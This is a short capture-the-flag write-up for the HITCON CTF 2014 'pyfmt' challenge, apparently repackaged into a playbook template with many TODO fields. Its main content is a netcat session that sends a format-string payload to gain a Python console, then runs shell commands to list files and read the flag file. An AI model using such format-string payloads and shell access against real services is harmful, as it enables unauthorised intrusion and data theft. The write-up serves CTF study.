# HITCON CTF 2014: PYFMT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A5672716F607BE23`
> Repository: ctfs/write-ups-2014
> Original path: hitcon-ctf-2014/pyfmt/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hitcon-ctf-2014/pyfmt/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Hitcon CTF 2014
**Difficulty:** 

## Description

(TODO) The flag is <REDACTED_FLAG>.

## Concept

Reproduce the documented solution for HITCON CTF 2014: PYFMT and recover the flag.

## Objective

Reproduce the documented solution for HITCON CTF 2014: PYFMT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up

## Tools

netcat, python

## Phases

### analysis: Write-up

(TODO) The flag is <REDACTED_FLAG>.

```bash
nc {target_ip} 8212
hello world!
who are U?
%104$1129p %104$hn
hi!                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  0x6b8254
bye!
Python 2.7.5 (default, Feb 11 2014, 07:46:25)
[GCC 4.8.2 20140120 (Red Hat 4.8.2-13)] on linux2
Type "help", "copyright", "credits" or "license" for more information.
(InteractiveConsole)
>>> import os; os.system('ls');
bin
boot
data
dev
etc
home
key_this.txt
lib
lib64
log
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
0
>>> os.system('cat key_this.txt');
<REDACTED_FLAG>
0
>>>
```

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `hitcon-ctf-2014/pyfmt/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hitcon-ctf-2014/pyfmt/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
